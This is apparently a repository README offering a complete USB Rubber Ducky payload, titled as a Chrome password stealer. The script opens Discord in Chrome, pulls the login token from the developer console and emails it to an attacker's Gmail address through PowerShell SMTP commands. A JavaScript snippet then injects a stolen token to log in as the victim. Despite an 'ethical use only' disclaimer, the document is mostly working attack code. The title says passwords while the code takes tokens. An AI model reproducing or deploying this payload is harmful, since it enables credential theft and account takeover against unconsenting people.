# Chrome password stealer:
### /!\ ETHICAL USE ONLY: I am not responsible in any way for the use you make of this payload. Make sure to only use this on someone if you have their permission, or use on your own devices.

This was made for relatively fast devices. If you intend to use this on slower machines, feel free to tweak it by increasing the delay between entries.
### Use:
You will first have to edit the text file and replace the capital text in brackets by the following information:
- The email you wish to send the password file from (Please do not use your main email address)
- Its password
- The email on which you want to recieve the passwords (can be the same)

For this to work, you will have to enable less secure app access. You can do so [here](https://myaccount.google.com/lesssecureapps).

**To use a discord token, open developper options in chrome and go to console (or ctrl shift + J) and paste the following:**

<pre><code>function login(token) {
setInterval(() => {
document.body.appendChild(document.createElement `iframe`).contentWindow.localStorage.token = `"${token}"`
}, 50);
setTimeout(() => {
location.reload();
}, 2500);
}

login('TOKEN HERE')`
</pre></code>

### Ducky code:
<pre><code>
REM Author: Guereak
REM Ducky chrome discord token stealer for Windows 10
Delay 1000
REM ----------- opens discord on chrome
GUI r
DELAY 500
STRING chrome
DELAY 400
ENTER
DELAY 600
STRING discord.com
DELAY 100
ENTER
DELAY 500
TAB
DELAY 100
TAB
DELAY 100
TAB
DELAY 100
TAB
DELAY 100
TAB
DELAY 100
TAB
DELAY 100
TAB
DELAY 100
ENTER
DELAY 2000
REM -------------------- opens developer console and copies token to clipboard
CONTROL SHIFT j
DELAY 1000
CONTROL RIGHT_BRACKET
DELAY 100
CONTROL RIGHT_BRACKET
DELAY 100
CONTROL RIGHT_BRACKET 
DELAY 100
CONTROL RIGHT_BRACKET
DELAY 100
CONTROL RIGHT_BRACKET
REM ----  non necessary up arrows, can remove if target never uses dev console
DELAY 100
UP
DELAY 50
UP
DELAY 50
UP
DELAY 50
UP
DELAY 50
UP
DELAY 50
UP
DELAY 50
UP
DELAY 50
UP
DELAY 50
UP
DELAY 50
UP
DELAY 50
DOWN
DELAY 50
DOWN
DELAY 50
DOWN
DELAY 50
RIGHT
DELAY 50
RIGHT
DELAY 50
TAB
DELAY 50
TAB
DELAY 100
CONTROL SHIFT m
DELAY 100
STRING token
DELAY 100
TAB
DELAY 50
TAB
DELAY 50
TAB
DELAY 50
ENTER
DELAY 100
TAB
DELAY 50
ENTER
DELAY 100
CONTROL c
DELAY 100
CONTROL SHIFT m
DELAY 100
ALT F4
DELAY 100
REM -------------- sends it by email using powershell
GUI r
DELAY 200
STRING powershell
ENTER
DELAY 500
STRING $SMTPServer = 'smtp.gmail.com'
ENTER
DELAY 100
STRING $SMTPInfo = New-Object Net.Mail.SmtpClient($SmtpServer, 587)
ENTER
DELAY 100
STRING $SMTPInfo.EnableSSL = $true
ENTER
DELAY 100
REM ---Make sure to enable less secure app access to sender's mail here: https://myaccount.google.com/lesssecureapps
STRING $SMTPInfo.Credentials = New-Object System.Net.NetworkCredential('SENDER'S EMAIL HERE@gmail.com', 'PASSWORD')
ENTER
DELAY 100
STRING $SMTPServer = $E = New-Object System.Net.Mail.MailMessage
ENTER
DELAY 100
STRING $E.From = 'SENDER'S MAIL@gmail.com'
ENTER
DELAY 100
STRING $E.To.Add('RECIEVER'S MAIL)
ENTER
DELAY 100
STRING $E.Subject = $env:UserName
ENTER
DELAY 100
STRING $E.Body = 
DELAY 50
CONTROL v
DELAY 50
ENTER
DELAY 100
STRING $F = $SMTPInfo.Send($E)
ENTER
DELAY 100
STRING exit
ENTER
</pre></code>